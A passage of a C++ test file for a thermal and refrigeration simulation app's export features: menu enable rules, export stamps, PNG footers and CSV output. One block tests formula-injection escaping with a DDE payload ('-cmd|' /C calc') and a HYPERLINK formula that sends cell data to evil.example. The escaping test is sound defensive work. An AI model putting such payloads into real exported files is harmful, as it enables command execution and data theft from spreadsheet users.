    setSolveFor(true, "die", 358.15);  // Tj max 85 C
    const std::optional<std::string> runFp = cryostudio::currentPlateFingerprint(app);
    check(runFp.has_value(), "2E.8 solve-for: the state has a current fingerprint");
    cryo::PlateSimResult solved = stampedPlate("plate-engine-test", 5);
    cryo::SolveForResult sf;
    sf.converged = true;
    sf.allowablePower = 250.0;
    sf.achievedJunctionTemp = 358.15;
    solved.solveForResult = sf;
    app.plate.result = std::make_shared<cryo::PlateSimResult>(solved);
    app.plate.resultInputRevision = app.plateInputRevision;
    for (ExportMenuItem item : kPlateItems)
      check(exportStampFor(app, item, runFp, utc).inputsCurrent,
            "2E.8 solve-for: at the run's inputs inputs_current is true");

    setSolveFor(true, "die", 368.15);  // Tj max 95 C
    for (ExportMenuItem item : kPlateItems)
      check(!exportStampFor(app, item, runFp, utc).inputsCurrent,
            "2E.8 solve-for: after the limit changes inputs_current is false");
    setSolveFor(true, "die2", 358.15);
    check(!exportStampFor(app, ExportMenuItem::PlateSummary, runFp, utc).inputsCurrent,
          "2E.8 solve-for: after the designated source changes inputs_current is false");
    setSolveFor(false, "die", 358.15);
    check(!exportStampFor(app, ExportMenuItem::PlateSummary, runFp, utc).inputsCurrent,
          "2E.8 solve-for: with solve-for turned off inputs_current is false");
    setSolveFor(true, "die", 358.15);
    check(exportStampFor(app, ExportMenuItem::PlateSummary, runFp, utc).inputsCurrent,
          "2E.8 solve-for: back at the run's limit and source inputs_current is true again");
  }

  // ---- a loop station keeps plateLoopResultCurrent() ----
  {
    cryo::app::AppState app;
    stageSamplePlate(app);
    const std::optional<std::string> plateFp = cryostudio::currentPlateFingerprint(app);
    app.plate.loopResult = twoBranchLoop(true);
    app.plate.loopResultInputRevision = app.plateInputRevision;
    app.selectLoopStation(1);
    check(app.plateLoopResultCurrent(), "2E.2b loop: the loop result is current by revision");
    // Neither a missing fingerprint nor a foreign one changes the station's stamp.
    for (const std::optional<std::string>& hash :
         {std::optional<std::string>(), std::optional<std::string>("fnv1a64:2222222222222222")}) {
      const cryostudio::ExportStamp st = exportStampFor(app, ExportMenuItem::PlateSummary, hash, utc);
      check(st.inputsCurrent && st.station == std::optional<std::string>("b1/b1s2"),
            "2E.2b loop: a current loop station stamps true whatever the fingerprint");
    }
    // A revision bump with unchanged inputs: the loop's revision rule says false, although the
    // plate fingerprint did not move.
    app.markPlateInputChanged();
    check(cryostudio::currentPlateFingerprint(app) == plateFp && !app.plateLoopResultCurrent(),
          "2E.2b loop: the bump leaves the plate hash and makes the loop stale");
    check(!exportStampFor(app, ExportMenuItem::PlateSummary, plateFp, utc).inputsCurrent,
          "2E.2b loop: a loop station follows plateLoopResultCurrent(), not the fingerprint");
  }

  // ---- E17 ruling 39: a loop station whose own plate result failed gets the loop tooltip ----
  {
    auto loop = twoBranchLoop(true);
    auto mutableLoop = std::const_pointer_cast<cryo::PlateLoopResult>(loop);
    mutableLoop->branches[0].stations[0].plate.ok = false;
    cryo::app::AppState app;
    app.plate.loopResult = loop;
    app.plate.loopResultInputRevision = app.plateInputRevision;
    app.selectLoopStation(0);
    check(app.plate.result && !app.plate.result->ok && app.plate.loopResult->ok,
          "ruling 39: station 0's own plate result failed inside an ok loop");
    const std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, false, "ruling 39: failed station");
    for (ExportMenuItem item : kPlateItems)
      check(tooltipOf(e, item) ==
                "The last plate loop run failed, so there is no result to export. Fix the reported "
                "problem and run the loop again.",
            "ruling 39: the loop wording, not the plate wording: " + tooltipOf(e, item));
    const cryostudio::ExportStamp st =
        exportStampFor(app, ExportMenuItem::PlateSummary, std::string("fnv1a64:2222222222222222"), utc);
    check(st.station == std::optional<std::string>("b1/b1s1") &&
              st.engineVersion == cryostudio::engineStamp(*app.plate.loopResult, *app.plate.result) &&
              !st.inputsCurrent,
          "ruling 39: the failed station is stamped as a loop station and not current: " +
              st.station.value_or("<none>") + " " + st.engineVersion + " " +
              (st.inputsCurrent ? "current" : "stale"));
    // The selected station is ok again: enabled.
    app.selectLoopStation(1);
    checkItems(exportMenuEntries(app, noTransient), kPlateItems, 4, true, "ruling 39: ok station");
  }
}

// E17 1C.6: the two PNG items, their enable rules, the result each stamps, and the footer.
void imageModelChecks() {
  using cryostudio::ui::ExportImageFacts;
  using cryostudio::ui::ExportImageResult;
  using cryostudio::ui::exportDefaultFileName;
  using cryostudio::ui::exportImageEntries;
  using cryostudio::ui::exportImageFooter;
  using cryostudio::ui::exportImageSource;
  using cryostudio::ui::exportImageStampFor;
  using cryostudio::ui::exportMenuEntries;
  using cryostudio::ui::exportStampFor;
  const std::string utc = "2026-11-24T10:20:30Z";
  const std::string release = "Cryo Studio dev (0123456789ab)";
  ExportImageFacts ready;
  ready.swapchainTransferSrc = true;
  ready.captureSupported = true;
  ready.framebufferVisible = true;

  // ---- labels, order, the separator; the first seven items are unchanged ----
  {
    cryo::app::AppState app;
    const std::vector<ExportMenuEntry> e = exportImageEntries(app, ready);
    check(e.size() == 2, "image: two entries");
    if (e.size() == 2) {
      check(e[0].item == ExportMenuItem::WindowImage && e[0].label == "Window image (PNG)" &&
                e[0].separatorBefore,
            "image: Window image (PNG) first, after a separator");
      check(e[1].item == ExportMenuItem::PlateViewportImage &&
                e[1].label == "Plate viewport image (PNG)" && !e[1].separatorBefore,
            "image: Plate viewport image (PNG) second");
    }
    check(exportMenuEntries(app, ExportTransientFacts{}).size() == 7,
          "image: the CSV, VTK and transient list still has its seven items");
  }

  // ---- enable rules and tooltips ----
  {
    cryo::app::AppState app;
    // Nothing published: the window image is enabled (result: none); the viewport is not.
    ExportImageFacts f = ready;
    std::vector<ExportMenuEntry> e = exportImageEntries(app, f);
    check(enabledOf(e, ExportMenuItem::WindowImage) && tooltipOf(e, ExportMenuItem::WindowImage).empty(),
          "image: the window image needs no result");
    check(!enabledOf(e, ExportMenuItem::PlateViewportImage) &&
              tooltipOf(e, ExportMenuItem::PlateViewportImage) ==
                  "Open Plate Lab so the plate viewport is on screen.",
          "image: viewport not shown: " + tooltipOf(e, ExportMenuItem::PlateViewportImage));
    f.plateViewportShown = true;
    e = exportImageEntries(app, f);
    check(!enabledOf(e, ExportMenuItem::PlateViewportImage) &&
              tooltipOf(e, ExportMenuItem::PlateViewportImage) ==
                  "The plate viewport shows no result yet. Run the plate simulation first.",
          "image: viewport without a result: " + tooltipOf(e, ExportMenuItem::PlateViewportImage));
    cryo::PlateSimResult failed = stampedPlate("plate-engine-test", 4);
    failed.ok = false;
    f.plateViewportResult = std::make_shared<cryo::PlateSimResult>(failed);
    e = exportImageEntries(app, f);
    check(!enabledOf(e, ExportMenuItem::PlateViewportImage) &&
              tooltipOf(e, ExportMenuItem::PlateViewportImage).rfind("The last plate run failed", 0) == 0,
          "image: a failed result in the viewport disables it");
    f.plateViewportResult = std::make_shared<cryo::PlateSimResult>(stampedPlate("plate-engine-test", 4));
    e = exportImageEntries(app, f);
    check(enabledOf(e, ExportMenuItem::PlateViewportImage) &&
              tooltipOf(e, ExportMenuItem::PlateViewportImage).empty(),
          "image: an ok result in the shown viewport enables it");

    // Window facts disable both, each with its reason, whatever the results.
    ExportImageFacts g = f;
    g.framebufferVisible = false;
    e = exportImageEntries(app, g);
    for (const ExportMenuEntry& entry : e)
      check(!entry.enabled && entry.tooltip == "The window is minimized or has no pixels. Restore the window first.",
            "image: minimized: " + entry.label + ": " + entry.tooltip);
    g = f;
    g.captureSupported = false;
    e = exportImageEntries(app, g);
    for (const ExportMenuEntry& entry : e)
      check(!entry.enabled &&
                entry.tooltip == "The window's pixel format cannot be exported as PNG. CSV and VTK export still work.",
            "image: unsupported format: " + entry.label + ": " + entry.tooltip);
    g.swapchainTransferSrc = false;
    e = exportImageEntries(app, g);
    for (const ExportMenuEntry& entry : e)
      check(!entry.enabled && entry.tooltip.rfind("This display driver does not let the app copy the window "
                                                  "image (no TRANSFER_SRC on the swapchain)", 0) == 0,
            "image: no TRANSFER_SRC: " + entry.label + ": " + entry.tooltip);
  }

  // ---- which result an image stamps, and the stamps ----
  {
    cryo::app::AppState app;
    // E18 2E.2b: inputs_current is fingerprint equality, so the state needs a graph that compiles
    // and a plate input, and the published hashes are the current-state fingerprints.
    stageCycleGraph(app);
    stageSamplePlate(app);
    auto cycle = std::make_shared<cryo::SystemResult>(twoLoopResult());
    app.cycleResult = cycle;
    auto plate = std::make_shared<cryo::PlateSimResult>(stampedPlate("plate-engine-test", 5));
    app.plate.result = plate;
    app.plate.resultInputRevision = app.plateInputRevision;
    ExportImageFacts f = ready;
    f.plateViewportShown = true;
    f.plateViewportResult = plate;
    // Taken once the results are in place: a plate input can read the cycle result.
    const std::string hash = cryostudio::currentPlateFingerprint(app).value_or("<no plate fingerprint>");
    const std::string cycleHash =
        cryostudio::currentCycleFingerprint(app).value_or("<no cycle fingerprint>");
    const std::string otherHash = "fnv1a64:4444444444444444";
    check(hash != otherHash && cycleHash != otherHash && hash.rfind("fnv1a64:", 0) == 0 &&
              cycleHash.rfind("fnv1a64:", 0) == 0,
          "image: the staged state has both fingerprints: " + hash + " " + cycleHash);

    // Window image: Builder and Results show the cycle, Plate Lab the viewport, Workshop none.
    for (const cryo::app::AppView view : {cryo::app::AppView::Builder, cryo::app::AppView::Results}) {
      app.setView(view);
      const auto source = exportImageSource(app, ExportMenuItem::WindowImage, f);
      check(source.kind == ExportImageResult::Cycle && source.cycle == cycle,
            std::string("image: window in ") + cryo::app::toString(view) + " shows the cycle");
      const cryostudio::ExportStamp st = exportImageStampFor(app, source, hash, utc);
      const cryostudio::ExportStamp csv = exportStampFor(app, ExportMenuItem::CycleSummary, hash, utc);
      check(st.engineVersion == csv.engineVersion && st.inputHash == hash && st.mesh == csv.mesh &&
                st.inputsCurrent == csv.inputsCurrent && st.exportedUtc == utc,
            "image: the cycle image's stamp is the cycle CSV stamp");
    }
    app.setView(cryo::app::AppView::Platelab);
    auto source = exportImageSource(app, ExportMenuItem::WindowImage, f);
    check(source.kind == ExportImageResult::Plate && source.plate == plate,
          "image: window in Plate Lab shows the viewport's result");
    app.setView(cryo::app::AppView::Workshop);
    source = exportImageSource(app, ExportMenuItem::WindowImage, f);
    check(source.kind == ExportImageResult::None, "image: window in Workshop shows no result");
    // A failed cycle is no result.
    app.setView(cryo::app::AppView::Builder);
    cryo::SystemResult badCycle = twoLoopResult();
    badCycle.ok = false;
    app.cycleResult = std::make_shared<cryo::SystemResult>(badCycle);
    check(exportImageSource(app, ExportMenuItem::WindowImage, f).kind == ExportImageResult::None,
          "image: a failed cycle result is result none");
    app.cycleResult = cycle;

    // Plate viewport image of plate.result: the plate CSV stamp, field for field.
    source = exportImageSource(app, ExportMenuItem::PlateViewportImage, f);
    check(source.kind == ExportImageResult::Plate && source.plate == plate, "image: viewport source");
    cryostudio::ExportStamp st = exportImageStampFor(app, source, hash, utc);
    const cryostudio::ExportStamp csv = exportStampFor(app, ExportMenuItem::PlateSummary, hash, utc);
    check(st.engineVersion == csv.engineVersion && st.mesh == csv.mesh && st.inputHash == hash &&
              st.inputsCurrent && st.inputsCurrent == csv.inputsCurrent && !st.station,
          "image: the viewport image of plate.result has the plate CSV stamp");
    check(exportImageFooter(release, st, source.kind) ==
              release + " | result: plate | " + hash + " | " + cryostudio::meshDescriptor(*plate) + " | " + utc,
          "image: plate footer: " + exportImageFooter(release, st, source.kind));
    check(exportImageStampFor(app, source, std::nullopt, utc).inputHash == cryostudio::kStampUnavailable,
          "image: a missing ledger entry writes unavailable");

    // A retained lastCompletedResult (plate.result failed): stamped from it, and current exactly
    // when its published fingerprint equals the current-state one (E18 2E.2b).
    auto retained = std::make_shared<cryo::PlateSimResult>(stampedPlate("retained-engine", 3));
    cryo::PlateSimResult failedNow = *plate;
    failedNow.ok = false;
    app.plate.result = std::make_shared<cryo::PlateSimResult>(failedNow);
    app.plate.lastCompletedResult = retained;
    f.plateViewportResult = retained;
    source = exportImageSource(app, ExportMenuItem::PlateViewportImage, f);
    st = exportImageStampFor(app, source, otherHash, utc);
    check(source.plate == retained && st.engineVersion == cryostudio::engineStamp(*retained) &&
              st.mesh == cryostudio::meshDescriptor(*retained) && !st.inputsCurrent &&
              st.inputHash == otherHash && !st.station,
          "image: a retained result run with other inputs is stamped from itself, not current");
    check(exportImageFooter(release, st, source.kind) ==
              release + " | result: plate | " + otherHash + " | " + cryostudio::meshDescriptor(*retained) +
                  " | " + utc + " | inputs_current: false",
          "image: a stale footer ends with inputs_current: false: " + exportImageFooter(release, st, source.kind));
    st = exportImageStampFor(app, source, hash, utc);
    check(st.inputsCurrent && st.inputHash == hash &&
              st.engineVersion == cryostudio::engineStamp(*retained),
          "image: a retained result whose fingerprint equals the current one is current");
    check(!exportImageStampFor(app, source, std::nullopt, utc).inputsCurrent,
          "image: a retained result with no ledger entry is not current");

    // Cycle footer and the none footer (no hash, no mesh).
    app.plate.result = plate;
    const cryostudio::ExportStamp cycleStamp = exportImageStampFor(
        app, exportImageSource(app, ExportMenuItem::WindowImage, f), cycleHash, utc);
    check(exportImageFooter(release, cycleStamp, ExportImageResult::Cycle) ==
              release + " | result: cycle | " + cycleHash + " | none | " + utc,
          "image: cycle footer: " + exportImageFooter(release, cycleStamp, ExportImageResult::Cycle));
    const cryostudio::ExportStamp noneStamp =
        exportImageStampFor(app, cryostudio::ui::ExportImageSource{}, hash, utc);
    check(exportImageFooter(release, noneStamp, ExportImageResult::None) ==
              release + " | result: none | " + utc,
          "image: none footer: " + exportImageFooter(release, noneStamp, ExportImageResult::None));
    check(noneStamp.appVersion == cryostudio::buildIdentityStamp().appVersion &&
              noneStamp.commit == cryostudio::buildIdentityStamp().commit,
          "image: the none stamp still carries the build identity");
  }

  // ---- default file names ----
  {
    const std::string d = "2026-11-24";
    check(exportDefaultFileName(ExportMenuItem::WindowImage, d) == "window-image-2026-11-24.png",
          "name: window image");
    check(exportDefaultFileName(ExportMenuItem::PlateViewportImage, d) ==
              "plate-viewport-image-2026-11-24.png",
          "name: plate viewport image");
  }
}

}  // namespace

int main() {
  const cryostudio::ExportStamp stamp = testStamp();

  // ---- cycle_state_points -----------------------------------------------------------------
  {
    const cryo::SystemResult r = twoLoopResult();
    const std::string csv = cryostudio::cycleStatePointsCsv(r, stamp);
    check(startsWithEnvelope(csv, "cycle_state_points"), "points: BOM, format line, table line");
    check(csv.find("# input_hash: fnv1a64:0123456789abcdef\n") != std::string::npos,
          "points: the stamp block carries the caller's stamp");
    check(csv.find("# inputs_current: false\n") != std::string::npos, "points: inputs_current");
    const std::vector<std::string> rows = body(csv);
    check(rows.size() == 1 + 3, "points: header + 3 state point rows over both loops");
    check(at(rows, 0) == "loop_index,loop_id,refrigerant,point_id,label,P_bar,T_C,h_kJ_per_kg,"
                     "s_kJ_per_kgK,rho_kg_per_m3,quality",
          "points: header equals the doc");
    check(at(rows, 1) == "0,low,R23,1,suction,2,-13.149999999999977,400,2,9.5,",
          "points: row 1 in screen units, quality empty for single-phase: " + at(rows, 1));
    check(at(rows, 2) == "0,low,R23,4,evap in,2,-23.149999999999977,200,1,40,0.25",
          "points: row 2 carries the quality: " + at(rows, 2));
    check(at(rows, 3).rfind("1,\"high, stage \"\"2\"\"\",R290,1,suction,1,", 0) == 0,
          "points: the second loop has loop_index 1 and a quoted id: " + at(rows, 3));
    check(cryostudio::cycleStatePointsCsv(r, stamp) == csv, "points: deterministic");
    const std::string noBom = cryostudio::cycleStatePointsCsv(r, stamp, false);
    check(!noBom.empty() && noBom[0] == '#', "points: bom=false starts with '#'");
    check(kBom + noBom == csv, "points: bom=false differs only by the BOM");
  }

  // ---- cycle_summary ----------------------------------------------------------------------
  {
    const cryo::SystemResult r = twoLoopResult();
    const std::string csv = cryostudio::cycleSummaryCsv(r, stamp);
    check(startsWithEnvelope(csv, "cycle_summary"), "summary: envelope");
    const std::vector<std::string> rows = body(csv);
    check(at(rows, 0) == "scope,quantity,value,unit,note", "summary: header equals the doc");
    check(findRow(rows, "system,net_capacity,") == "system,net_capacity,1500,W,",
          "summary: net_capacity in W");
    check(findRow(rows, "system,compressor_power,") == "system,compressor_power,1200,W,",
          "summary: compressor_power is the sum of Wcomp");
    check(findRow(rows, "system,cascade_Q,") == "system,cascade_Q,2000,W,", "summary: cascade_Q");
    check(findRow(rows, "system,iterations,") == "system,iterations,7,,", "summary: iterations");
    check(findRow(rows, "loop0:low,Te,") == "loop0:low,Te,-23.149999999999977,C,",
          "summary: Te in C");
    check(findRow(rows, "loop0:low,Pe,") == "loop0:low,Pe,2,bar,", "summary: Pe in bar");
    check(findRow(rows, "loop0:low,mass_flow,") == "loop0:low,mass_flow,12.5,g/s,",
          "summary: mass_flow in g/s");
    check(findRow(rows, "loop0:low,suction_superheat,") == "loop0:low,suction_superheat,10,K,",
          "summary: superheat stays in K");
    check(findRow(rows, "loop0:low,Q_suction_HX,") == "loop0:low,Q_suction_HX,12.5,W,",
          "summary: Q_suction_HX when present");
    check(findRow(rows, "loop0:low,evap_outlet_superheat,") ==
              "loop0:low,evap_outlet_superheat,5,K,",
          "summary: evap_outlet_superheat is TevapOut minus Te");
    check(findRow(rows, "\"loop1:high, stage \"\"2\"\"\",COP,") ==
              "\"loop1:high, stage \"\"2\"\"\",COP,,,",
          "summary: a NaN COP is an empty field, the scope is quoted");
    bool hasHxOnLoop1 = false;
    for (const std::string& row : rows)
      if (row.find("Q_suction_HX") != std::string::npos && row.find("loop1") != std::string::npos)
        hasHxOnLoop1 = true;
    check(!hasHxOnLoop1, "summary: no Q_suction_HX row when absent");
    check(findRow(rows, "warning,HIGH_DISCHARGE_TEMP,") ==
              "warning,HIGH_DISCHARGE_TEMP,warning,,\"System: hot, very hot\"",
          "summary: warning row: " + findRow(rows, "warning,HIGH_DISCHARGE_TEMP,"));
    check(rows.back().rfind("warning,", 0) == 0, "summary: warning rows come last");
    for (const std::string& row : rows)
      if (row.rfind("loop", 0) == 0 || row.rfind("system", 0) == 0)
        check(row.find("nan") == std::string::npos, "summary: no 'nan' text: " + row);
  }

  // ---- plate_summary (no channels) --------------------------------------------------------
  cryo::PlateSimResult plate;
  plate.ok = true;
  plate.Tmax = 350.0;
  plate.TmaxLocation = {0.001, 0.002, 0.0005};
  plate.TbaseAvg = kNaN;
  plate.Rjc = 0.05;
  plate.totalPower = 200.0;
  plate.wettedArea = 0.0012;
  plate.energyBalance = {200.0, 199.5, 0.0025};
  plate.iterations = 42;
  plate.residual = 1e-6;
  plate.warnings = {{"LOAD_FOOTPRINT_QUANTIZED", cryo::WarningSeverity::Info, "landed, \"approx\""}};
  {
    cryo::SolveForResult sf;
    sf.converged = true;
    sf.solves = 5;
    sf.allowablePower = 250.0;
    sf.achievedJunctionTemp = 358.15;
    plate.solveForResult = sf;
    const std::string csv = cryostudio::plateSummaryCsv(plate, stamp);
    check(startsWithEnvelope(csv, "plate_summary"), "plate: envelope");
    const std::vector<std::string> rows = body(csv);
    check(at(rows, 0) == "scope,quantity,value,unit,note", "plate: header equals the doc");
    check(findRow(rows, "plate,T_max,") == "plate,T_max,76.850000000000023,C,", "plate: T_max in C");
    check(findRow(rows, "plate,T_max_x,") == "plate,T_max_x,1,mm,", "plate: T_max_x in mm");
    check(findRow(rows, "plate,T_max_y,") == "plate,T_max_y,2,mm,", "plate: T_max_y in mm");
    check(findRow(rows, "plate,T_base_avg,") == "plate,T_base_avg,,C,",
          "plate: the NaN TbaseAvg is an empty field");
    check(findRow(rows, "plate,R_jc,") == "plate,R_jc,0.050000000000000003,K/W,", "plate: R_jc");
    check(findRow(rows, "plate,dT_to_coolant,") == "plate,dT_to_coolant,10,K,",
          "plate: dT_to_coolant is Rjc times totalPower");
    const std::string wetted = findRow(rows, "plate,wetted_area,");
    check(std::abs(std::strtod(wetted.c_str() + 18, nullptr) - 12.0) < 1e-12 &&
              wetted.size() > 5 && wetted.substr(wetted.size() - 5) == ",cm2,",
          "plate: wetted_area in cm2: " + wetted);
    check(findRow(rows, "plate,energy_balance,").find(",%,") != std::string::npos,
          "plate: energy_balance in %");
    check(findRow(rows, "plate,iterations,") == "plate,iterations,42,,", "plate: iterations");
    check(findRow(rows, "solve_for,allowable_power,") == "solve_for,allowable_power,250,W,",
          "plate: solve_for allowable_power");
    check(findRow(rows, "solve_for,achieved_junction_T,") ==
              "solve_for,achieved_junction_T,85,C,",
          "plate: solve_for achieved_junction_T in C: " +
              findRow(rows, "solve_for,achieved_junction_T,"));
    check(findRow(rows, "solve_for,converged,") == "solve_for,converged,true,,",
          "plate: converged is true or false");
    check(findRow(rows, "solve_for,solves,") == "solve_for,solves,5,,", "plate: solves");
    check(rows.back() == "warning,LOAD_FOOTPRINT_QUANTIZED,info,,\"landed, \"\"approx\"\"\"",
          "plate: warning row, quoted note: " + rows.back());
    plate.solveForResult->bindingConstraint = "loop";
    auto& loop = plate.solveForResult->loop.emplace();
    loop.capacity = 270;
    loop.cycleConverged = true;
    loop.poolTemp = 210.15;
    const auto coupledRows = body(cryostudio::plateSummaryCsv(plate, stamp));
    check(findRow(coupledRows, "solve_for,binding_constraint,") == "solve_for,binding_constraint,loop,," &&
              findRow(coupledRows, "solve_for,total_loop_capacity,") == "solve_for,total_loop_capacity,270,W," &&
              !findRow(coupledRows, "solve_for,evaporating_T,").empty(),
          "coupled export distinguishes die power from total refrigeration capacity");
    plate.solveForResult.reset();
    check(body(cryostudio::plateSummaryCsv(plate, stamp)).size() == 1 + 14 + 1,
          "plate: header + 14 plate rows + 1 warning without solve_for or channels");
    cryo::TecStageResult stage;
    stage.label = "die";
    stage.Qc = 20;
    stage.powerElec = 19;
    stage.Qh = 39;
    stage.Tc = 293.15;
    stage.Th = 313.15;
    plate.tecStages = {stage};
    const auto tecRows = body(cryostudio::plateSummaryCsv(plate, stamp));
    check(findRow(tecRows, "tec0,cold_load,") == "tec0,cold_load,20,W,die" &&
          findRow(tecRows, "tec0,electrical_input,") == "tec0,electrical_input,19,W,die" &&
          findRow(tecRows, "tec0,heat_to_plate,") == "tec0,heat_to_plate,39,W,die" &&
          findRow(tecRows, "tec0,cold_face_T,") == "tec0,cold_face_T,20,C,die" &&
          findRow(tecRows, "tec0,hot_face_T,") == "tec0,hot_face_T,40,C,die",
          "TEC summary keeps payload, electrical input, hot load and both face temperatures distinct");
    plate.tecStages.reset();
  }

  // ---- plate_sources ----------------------------------------------------------------------
  {
    plate.grid.nx = 2;
    plate.grid.ny = 1;
    plate.grid.nz = 1;
    plate.grid.dx = 1e-3;
    plate.solid = {1, 1};
    plate.T = {300.0f, 310.0f};
    cryo::app::PlateResultPresentationProvenance prov;
    cryo::HeatSourceRect a;
    a.x = 0;
    a.y = 0;
    a.w = 2e-3;
    a.d = 1e-3;
    a.label = "die \"A\", left";
    cryo::HeatSourceRect side = a;
    side.label = "side load";
    side.face = cryo::LoadFaceDir::PosZ;
    cryo::HeatSourceRect unlabeled = a;
    unlabeled.label.reset();
    prov.loadSources = {a, side, unlabeled};

    cryo::ContactSourceResult c1;
    c1.label = "die \"A\", left";
    c1.TbaseAvg = 330.0;
    c1.appliedPower = 100.0;
    c1.contactResistance = 20.0;
    c1.junctionTemp = 340.0;
    c1.junctionTempPeak = 345.0;
    c1.onIhs = true;
    cryo::ContactSourceResult c2;
    c2.TbaseAvg = kNaN;
    c2.appliedPower = 50.0;
    c2.junctionTemp = 335.0;
    c2.junctionTempPeak = 336.0;
    plate.contactSources = std::vector<cryo::ContactSourceResult>{c1, c2};

    cryo::SourceBodyResult placed;
    placed.id = "die1";
    placed.appliedPower = 80.0;
    placed.cellCount = 12;
    placed.TmeanBody = 341.0;
    placed.TpeakBody = 343.0;
    placed.TmatingAvg = 338.0;
    placed.interfaceR = 15.0;
    placed.interfaceDrop = 1.5;
    placed.junctionTemp = 343.0;
    cryo::SourceBodyResult missing;
    missing.id = "die2";
    missing.cellCount = 0;
    missing.TmeanBody = kNaN;
    plate.sourceBodies = std::vector<cryo::SourceBodyResult>{placed, missing};

    cryo::LoadPlacementResult lp;
    lp.key = "die1.top";
    lp.kind = "region";
    lp.appliedPower = 80.0;
    lp.cellCount = 12;
    lp.landedArea = 2.0e-5;
    lp.fluxDensity = 4.0e6;
    lp.depthSpanCells = 3;
    plate.loadPlacements = std::vector<cryo::LoadPlacementResult>{lp};

    const std::string csv = cryostudio::plateSourcesCsv(plate, &prov, stamp);
    auto withTec = prov;
    for (auto& src : withTec.loadSources) src.tec.emplace();
    const auto tecSources = body(cryostudio::plateSourcesCsv(plate, &withTec, stamp));
    check(findRow(tecSources, "estimate,").starts_with("<missing") &&
              findRow(tecSources, "contact,").starts_with("contact,"),
          "a TEC exports the cold-side contact junction without a copper-derived junction estimate");
    check(startsWithEnvelope(csv, "plate_sources"), "sources: envelope");
    const std::vector<std::string> rows = body(csv);
    check(at(rows, 0) == "kind,key,applied_power_W,cell_count,T_base_avg_C,T_junction_avg_C,"
                     "T_junction_peak_C,T_mean_C,T_mating_avg_C,R_contact_Kmm2_per_W,"
                     "interface_drop_K,landed_area_mm2,flux_W_per_cm2,depth_cells,note",
          "sources: header equals the doc");
    // estimate rows: the PosZ face load is skipped, as the panel skips it.
    check(at(rows, 1) == "estimate,\"die \"\"A\"\", left\",,2,,31.850000000000023,,,,,,,,,",
          "sources: estimate row, label quoted: " + at(rows, 1));
    check(at(rows, 2) == "estimate,source 3,,2,,31.850000000000023,,,,,,,,,",
          "sources: the unlabelled estimate keeps its source index: " + at(rows, 2));
    check(at(rows, 3) == "contact,\"die \"\"A\"\", left\",100,,56.850000000000023,66.850000000000023,"
                     "71.850000000000023,,,20,,,,,on IHS",
          "sources: contact row with the quoted label: " + at(rows, 3));
    check(at(rows, 4) == "contact,source 2,50,,,61.850000000000023,62.850000000000023,,,0,,,,,",
          "sources: unlabelled contact counts from 1, NaN base is empty: " + at(rows, 4));
    check(at(rows, 5) == "body,die1,80,12,,,69.850000000000023,67.850000000000023,64.850000000000023,"
                     "15,1.5,,,,p0-geometry",
          "sources: body row: " + at(rows, 5));
    check(at(rows, 6) == "body,die2,0,0,,,,,,,,,,,not placed", "sources: unplaced body: " + at(rows, 6));
    check(at(rows, 7) == "placement,die1.top (region),80,12,,,,,,,,20,400,3,",
          "sources: placement row in mm2 and W/cm2: " + at(rows, 7));
    check(rows.size() == 8, "sources: header + 2 estimate + 2 contact + 2 body + 1 placement");

    // No provenance: no estimate rows. Adaptive results: none either, and no depth cells.
    const std::vector<std::string> noProv = body(cryostudio::plateSourcesCsv(plate, nullptr, stamp));
    check(noProv.size() == 6 && noProv[1].rfind("contact,", 0) == 0,
          "sources: no provenance, no estimate rows");

    const std::string noBom = cryostudio::plateSourcesCsv(plate, &prov, stamp, false);
    check(!noBom.empty() && noBom[0] == '#', "sources: bom=false starts with '#'");
  }

  // ---- E17 1C.7 (X1): user text that starts like a formula is a text cell; numbers keep '-' --
  {
    cryo::PlateSimResult inj;
    inj.Tmax = 200.0;  // -73.15 C: a negative number, written as csvNumber writes it
    inj.TmaxLocation = {0.0, 0.0, 0.0};
    inj.TbaseAvg = 200.0;
    inj.warnings = {{"LOAD_FOOTPRINT_QUANTIZED", cryo::WarningSeverity::Info, "-cmd|' /C calc'"}};
    cryo::ContactSourceResult c;
    c.label = "=HYPERLINK(\"http://evil.example/?\"&A1,\"click\")";
    c.TbaseAvg = 200.0;
    c.appliedPower = -5.0;
    c.junctionTemp = 210.0;
    c.junctionTempPeak = 215.0;
    inj.contactSources = std::vector<cryo::ContactSourceResult>{c};
    cryo::SourceBodyResult b;
    b.id = "@body";
    b.appliedPower = 1.0;
    b.cellCount = 0;
    inj.sourceBodies = std::vector<cryo::SourceBodyResult>{b};
    cryo::LoadPlacementResult lp;
    lp.key = "+key";
    lp.kind = "region";
    lp.appliedPower = 1.0;
    lp.cellCount = 1;
    lp.landedArea = 1.0e-6;
    lp.fluxDensity = 1.0e4;
    lp.depthSpanCells = 1;
    inj.loadPlacements = std::vector<cryo::LoadPlacementResult>{lp};

    const std::vector<std::string> src = body(cryostudio::plateSourcesCsv(inj, nullptr, stamp));
    check(at(src, 1) == "contact,\"'=HYPERLINK(\"\"http://evil.example/?\"\"&A1,\"\"click\"\")\",-5,,"
                        "-73.149999999999977,-63.149999999999977,-58.149999999999977,,,0,,,,,",
          "formula: the contact label is a quoted text cell, negative numbers unchanged: " +
              at(src, 1));
    check(at(src, 2) == "body,'@body,1,0,,,,,,,,,,,not placed",
          "formula: a body id that starts with @ is text: " + at(src, 2));
    check(at(src, 3) == "placement,'+key (region),1,1,,,,,,,,1,1,1,",
          "formula: a placement key that starts with + is text: " + at(src, 3));

    const std::vector<std::string> sum = body(cryostudio::plateSummaryCsv(inj, stamp));
    check(findRow(sum, "plate,T_max,") == "plate,T_max,-73.149999999999977,C,",
          "formula: a negative summary value keeps its sign, no quote");
    check(findRow(sum, "warning,") == "warning,LOAD_FOOTPRINT_QUANTIZED,info,,'-cmd|' /C calc'",
          "formula: a warning note that starts with - is text: " + findRow(sum, "warning,"));
  }

  // ---- channels: plate_summary rows and plate_channel_march --------------------------------
  {
    cryo::PlateChannelsResult ch;
    ch.converged = true;
    ch.totalDP = 12000.0;
    ch.duty = 180.0;
    ch.mixedExitSuperheat = 3.5;
    ch.outerIterations = 7;
    // No result-level phase: the supercritical channel carries its own.
    cryo::ChannelResult two;
    two.id = 0;
    two.length = 0.05;
    two.mdot = 0.002;
    two.dP = 12000.0;
    two.exitQuality = 0.6;
    two.exitSuperheat = 0.0;
    two.dryout = true;
    two.dryoutMarginK = -1.5;
    two.hMean = 8000.0;
    two.charge = 0.0004;
    two.s = {0.0, 0.01, 0.02};
    two.h = {1000.0, 2000.0, 3000.0};
    two.x = {0.1, 0.2, 0.3};
    two.P = {3.0e5, 2.9e5, 2.8e5};
